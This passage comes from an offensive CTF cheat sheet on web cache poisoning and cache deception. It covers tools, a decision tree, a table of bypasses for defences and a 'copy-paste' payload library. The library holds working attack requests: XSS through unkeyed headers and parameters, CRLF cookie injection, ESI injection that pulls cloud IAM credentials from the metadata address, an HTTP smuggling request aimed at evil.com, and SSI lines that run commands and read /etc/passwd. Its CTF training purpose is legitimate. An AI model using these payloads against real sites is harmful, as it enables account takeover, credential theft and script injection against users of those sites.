20. **WCD + JWT in body**: `/api/me/x.css` cached with `{"token":"<JWT>"}` → JWT theft → ATO.
21. **Cache-Key includes `Authorization` header default — null/blank for anon → poisoned**.
22. **JSONP callback param echoed into body** → cached `callback=<XSS>`.
23. **`If-None-Match` etag oracle** to confirm cached state without re-fetch.
24. **Local-cache (browser/SW) deception**: service worker caches an admin page via `fetch` mishandling.
25. **Cache + open redirect chain** to land victim on a poisoned URL.

---

## 30. Tools

| Tool                   | Use                                                                  |
|------------------------|----------------------------------------------------------------------|
| **Burp Param Miner**   | Discovers unkeyed headers + params. Required tool.                   |
| **Burp Repeater**      | Manual probe-and-verify loop.                                        |
| **Burp Comparer**      | Diff two cached responses byte-by-byte.                              |
| **Burp Turbo Intruder**| Fast race / high-volume cache testing.                               |
| **kettle / smuggler**  | HTTP request smuggling automation (for chain).                       |
| **paramspider**        | Wayback-based parameter discovery.                                   |
| **Arjun**              | Hidden HTTP parameter brute-force.                                    |
| **HTTPing / `curl -w`**| Measure `time_total` to verify cache HIT vs origin.                   |
| **wcde** (Web Cache Deception scanner) | Path-confusion sweep.                                 |
| **autorize**           | Find auth-context responses (for WCD).                                |
| **PortSwigger Top 10 archives** | Yearly research highlights — read them.                     |
| **`Cf-Cache-Status` recon scripts** | Confirm CDN per-route.                                   |
| **CDN Detector / Wappalyzer** | Identify CDN per-URL.                                         |

### 30.1 Param Miner config for CTF

- Bucket: "Use all in built-in word lists".
- "Add 'fcbz' cache-buster": yes.
- "Skip uncached responses": no (some bugs only fire on MISS).
- "Identify common headers": yes.
- "Bypass cache": yes initially, no for poisoning attempt.

### 30.2 Detect cache with one curl

```bash
for i in 1 2 3; do
  curl -sk -o /dev/null -w "%{time_total} %{http_code} %{http_header}\n" \
    -H 'X-Cache-Probe: 1' "https://target.com/?cb=$RANDOM"
done
```

Identical `time_total` → no caching. Drop from ~500ms to <50ms → CDN cache hit.

---

## 31. Decision tree (top-down per challenge)

```
Is response cached?
├─ NO  → not a cache challenge (or cache only on certain routes — try /, /static/*, /css/*)
└─ YES → fingerprint CDN (§2)
         ↓
         Is challenge about LEAK (PII) or POISON (XSS/redirect)?
         ├─ LEAK   → WCD path
         │          ↓
         │          Try /me.css, /me/x.css, /me;x.css, /me%2fx.css, all extensions
         │          Confirm anon GET returns auth-user body → win
         │          If not → bot/admin visit trigger
         │
         └─ POISON → WCP path
                    ↓
                    Param Miner: unkeyed headers + params?
                    ├─ YES → reflect-into-body? → poison body via header
                    │        reflect-into-Set-Cookie? → session fixation
                    │        reflect-into-redirect? → poisoned redirect
                    └─ NO  → cache-key cloaking (§6) / HPP (§7) / encoding (§8)
                              ↓ Still no?
                              Smuggle to inject header (§22)
                              Or ESI (§12) if Varnish
                              Or CRLF response split (§4.9 / §27)
         ↓
         Verify: poison the canonical URL, fetch clean → confirm cached.
         Impact: XSS / redirect / config / Set-Cookie / SSRF (ESI) / DoS.
```

---

## 32. Defense → bypass quick map

| Defense                                        | Bypass                                                |
|------------------------------------------------|-------------------------------------------------------|
| `Cache-Control: private, no-store`             | CDN configured "Cache Everything" overrides           |
| `Vary: *`                                      | Most caches refuse to cache — but app may set `Vary` only sometimes |
| Sanitize header reflections                    | Header name itself reflected (e.g., key into `Vary`)  |
| Cache keys include `Authorization` header      | Anon requests still share the empty-auth key          |
| `Vary: Cookie`                                 | Set first to defeat WCD — but does CDN honour it?    |
| Static-extension allowlist                     | Find one origin path that routes despite extension    |
| Strip `X-Forwarded-Host`                       | Look for `X-Host`, `X-Forwarded-Server`, `Forwarded`  |
| Allowlist param `utm_*` ignored in key          | Use a *different* unkeyed param                       |
| URL normalization at edge                       | Find one delimiter the normalizer misses              |
| `Cache-Control: no-store` honoured             | Try `Surrogate-Control` (CDN-only) override           |

---

## 33. Payload library (copy-paste, organised by goal)

### 33.1 Unkeyed-header detection (Burp Repeater)

```
GET /?cb=BUST1 HTTP/1.1
Host: target.com
X-Forwarded-Host: leakA.attacker.com
X-Forwarded-Scheme: leakB
X-Forwarded-Proto: leakC
X-Original-URL: /leakD
X-Rewrite-URL: /leakE
X-Host: leakF.attacker.com
X-HTTP-Method-Override: PUT
Forwarded: host=leakG.attacker.com;proto=https
True-Client-IP: 9.9.9.9
X-Wap-Profile: leakH.attacker.com/p.xml
X-Forwarded-For: 9.9.9.9, evilX
Via: 9.9.9.9
Origin: https://leakK.attacker.com
Referer: https://leakL.attacker.com
User-Agent: leakM
```

After: send WITHOUT headers, same `?cb=BUST1` → grep response for `leakA..M`.

### 33.2 XSS via X-Forwarded-Host

```
GET /?cb=POISONX HTTP/1.1
Host: target.com
X-Forwarded-Host: x"><script>alert(document.domain)</script>x.attacker.com
```

### 33.3 XSS via unkeyed query param

```
GET /?cb=POISONY&utm_source="><script>alert(1)</script> HTTP/1.1
Host: target.com
```

Now request bare `/?cb=POISONY` from clean session → if cached → reflects XSS.

### 33.4 Set-Cookie injection via CRLF (when CDN allows)

```
GET / HTTP/1.1
Host: target.com
X-Forwarded-Host: x%0d%0aSet-Cookie:%20session=fixed%0d%0a
```

### 33.5 ESI injection

```
GET /?q=<esi:include%20src="http://169.254.169.254/latest/meta-data/iam/security-credentials/"%2F> HTTP/1.1
Host: target.com
Surrogate-Capability: server="ESI/1.0"
```

### 33.6 WCD sweep — every delimiter × extension

```
/me.css
/me/x.css
/me;x.css
/me/.css
/me%2fx.css
/me%00x.css
/me%0ax.css
/me%2ex.css
/me%3bx.css
/me\x.css
/me!x.css
/me$x.css
/me,x.css
/me:x.css
/me@x.css
/me.x.css
/me/x.js
/me/x.png
/me/x.svg
/me/x.woff
/me/x.woff2
/me/x.ico
/me/x.map
/me/x.json
/me/foo/bar/x.css
/api/me/x.css
/api/users/me/x.json
/account/x.css
/profile/x.png
/billing/x.css
/orders/x.json
/admin/x.css
/dashboard/x.svg
```

Run with Burp Intruder. For each: 1) confirm 200 + body matches `/me`, 2) confirm `X-Cache: HIT` on retry, 3) bot/victim trigger, 4) reread.

### 33.7 HPP cache split

```
GET /?utm_source=normal&utm_source=<script>alert(1)</script> HTTP/1.1
Host: target.com
```

### 33.8 Smuggling-cache combo (CL.TE)

```
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 4

1
A
0

GET /home HTTP/1.1
Host: target.com
X-Forwarded-Host: evil.com

```

### 33.9 Cache deception via Accept header

```
GET /api/me HTTP/1.1
Host: target.com
Accept: text/css
Cookie: session=<victim>
```

Some apps return CSS-typed but JSON-bodied response → cached under `Accept: text/css` Vary.

### 33.10 Path traversal cache desync

```
GET /static/../api/me/x.css HTTP/1.1
Host: target.com
```

CDN normalizes → `/api/me/x.css`. Origin keeps raw → resolves to `/api/me`. Cached.

### 33.11 Range cache truncate

```
GET /script.js HTTP/1.1
Host: target.com
Range: bytes=0-10
```

If cache stores 206 as 200 → truncated payload served to everyone.

### 33.12 CRLF in URL path

```
GET /home%0d%0a%0d%0aGET%20/admin%20HTTP/1.1%0d%0aHost:%20target.com%0d%0a%0d%0a HTTP/1.1
Host: target.com
```

(Rare — most stacks block, but some custom Nginx confs miss it.)

### 33.13 ESI debug (Akamai-only)

```
<esi:debug/>
```

Dumps cache state if ESI 1.0 enabled.

### 33.14 SSI

```
<!--#exec cmd="id" -->
<!--#include virtual="/etc/passwd" -->
<!--#echo var="DATE_LOCAL" -->
```

---

## 34. Pre-attack recon checklist (every challenge)

1. **Confirm cache exists**: `curl -I` twice. `Age:` grows? `X-Cache: HIT`? `Cf-Cache-Status: HIT`?
2. **Fingerprint CDN** via response headers (§2).
3. **Map cacheable routes**: hit each route 2× — note which return identical body+timing.
4. **Param Miner**: against every cacheable route, "Guess headers" + "Guess params" with bucket "cache-poisoning".
5. **Map reflections**: any user-controlled input echoed in body? In `<canonical>`? In `Set-Cookie`? In redirect `Location`?
6. **Test WCD path**: every path of form `/<authed-route>/<random>.css` with logged-in cookie.
7. **Check Vary**: does origin set it? Does CDN honour it?
8. **Check static-extension allowlist**: which extensions does CDN aggressively cache? (test `.css`, `.js`, `.png`, `.svg`, `.woff`, `.woff2`, `.ico`, `.map`, `.json`).
9. **Check delimiters** the CDN treats as path terminators (§18.6).
10. **Check unkeyed query**: `?utm_source=X` reflected? `?id=X` reflected?
11. **Cache-buster discipline**: every probe → unique `?cb=`.
12. **Smuggling**: is the chain TE/CL vulnerable? If so, smuggling-assisted poisoning is open.

---

## 35. One-request fingerprint spray (when you need to triage fast)

A single Repeater request that simultaneously probes:

```
GET /?cb=$RANDOM&utm_source=PROBE-PARAM HTTP/1.1
Host: target.com
X-Forwarded-Host: PROBE-XFH.attacker.com
X-Forwarded-Scheme: PROBE-XFS
X-Original-URL: /PROBE-XOU
X-HTTP-Method-Override: PROBE-XHMO
X-Host: PROBE-XH.attacker.com
Forwarded: host=PROBE-FWD.attacker.com
Cookie: lang=PROBE-COOKIE
User-Agent: PROBE-UA
Referer: https://PROBE-REF.attacker.com
Accept-Language: PROBE-LANG
```

Then `curl -i 'https://target.com/?cb=$SAME'` — grep response for which `PROBE-*` tokens land. Each hit = candidate unkeyed input.

---

## 36. Common gotchas & one-liners

- **Cache-buster discipline first** — without it, you'll either fail to reproduce or poison the actual CTF infrastructure for other competitors (and may get banned).
- `Age: 0` means MISS (fresh from origin). `Age: 42` means HIT (42 seconds old).
- `Vary: *` makes a response **uncacheable** in standards-compliant caches. Some CDNs ignore.
- Cloudflare's default config: query string is *not* in cache key. Unkeyed query = primary attack surface.
- Cloudflare "Cache Everything" page rule completely changes behavior — assume it's set if you see `Cf-Cache-Status: HIT` on dynamic pages.
- CloudFront's "Origin Cache Behavior" can include only whitelisted headers in the forwarded request — if your custom header isn't forwarded, origin never sees it.
- Akamai's `X-Akamai-Pragma: include-cached-headers` debug header (when allowed) dumps cache state.
- Burp Param Miner needs to be re-run if you change `Host` or path — different cache contexts.
- WCD against APIs that return JSON works *only* if the static extension fools the CDN's content-type classification — most modern CDNs only cache `.css/.js/.png` by extension. JSON files cached when extension matches.
- `Set-Cookie` is often blocked from caching by spec — but CDNs configured with custom rules may cache it.
- Static-asset paths like `/static/`, `/assets/`, `/dist/`, `/_next/static/` are nearly always cached aggressively.
- Cache TTL: try and identify it. `Age:` near `max-age:` = about to expire. Use to time your poison.
- Browser cache + CDN cache + origin cache may all be in play. Always test in incognito with cache disabled to isolate CDN behavior.
- Service workers can act as a *client-side* cache layer with their own deception bugs.
- When you can't trigger the bot, find a path that the bot already visits periodically (e.g., `/api/me` on a dashboard auto-refresh) — that becomes your trigger.
- Sometimes the simplest poison is just `Host: evil.com` — many apps use the raw Host header and CDN passes it through.
- Comma-separated header values (`X-Forwarded-For: a, b, c`) — back-end picks first/last; CDN normalizes. Discrepancy is a key cache cloak.
- Always send through Burp — `curl -i` may auto-decode/normalize before showing you.
- HTTP/2 + cache: pseudo-headers (`:path`, `:authority`) sometimes survive into header injection if origin is HTTP/1.1.
- When stuck on a WCD challenge, look for **POST endpoints** that the front-end converts to GET for SSR/CSR-hydration → those GETs are cacheable and contain personalized data.
- `If-None-Match` ETag oracle: if the CDN returns `304 Not Modified` for an ETag you guessed, you've confirmed a cached entry exists without fetching it. Useful for blind poisoning verification.

---

## 37. Sources / further reading (keep offline)

- **James Kettle, "Practical Web Cache Poisoning"** (Black Hat USA 2018) — foundational paper.
- **James Kettle, "Web Cache Entanglement: Novel Pathways to Poisoning"** (BHUSA 2020) — modern cache-key attacks.
- **James Kettle, "HTTP/2: The Sequel is Always Worse"** (BHUSA 2021) — H2-downgrade smuggling-cache combo.
- **Omer Gil, "Web Cache Deception Attack"** (BlackHat USA 2017 / OWASP) — the WCD paper.
- **PortSwigger Web Security Academy**: Web Cache Poisoning, Web Cache Deception labs.
- **PortSwigger "Gotta cache 'em all"** (2024) — modern WCD delimiter research by Martin Doyhenard.
- **HackTricks /pentesting-web/cache-deception** + **/cache-poisoning**.
- **PayloadsAllTheThings/Web Cache Deception** + **/Web Cache Poisoning**.
- **Cloudflare blog** on cache-key design + page rules.
- **Akamai delimiter-confusion advisory** (2023) — Path-Parameter Cache Confusion.
- **Iustin "rcerc" Ladunca** — bug bounty disclosures on WCD chains.
- **Albinowax (James Kettle) Burp Param Miner** docs + extension source.
- **Web Cache Vulnerability Scanner** by Hackmanit — open-source.
- **HackTheBox / HackerOne disclosed reports** — search "web cache poisoning", "web cache deception". Pay attention to Reddit, Shopify, Github, Cloudflare, PayPal disclosures.
- **Real-World CTF 2023 "Be-a-Magician"** — modern WCP chain.
- **DiceCTF 2024 / SekaiCTF 2023** — WCD challenges featuring Akamai delimiter trick.
- **CSAW 2023 "cachet"** — Varnish ESI exploitation.
- **0CTF 2022 / 2024** — request smuggling + cache poisoning chains.
- **PortSwigger Top 10 Web Hacking Techniques** — yearly. Cache class wins every other year.

---

**Print this. Drill the §35 fingerprint spray + §31 decision tree until you can identify cache class + plant in <2 min. Hard cache CTF = the same WCP/WCD you already know, behind one more normalization quirk. Read every CDN's "cache key" doc once — that's what wins challenges.**
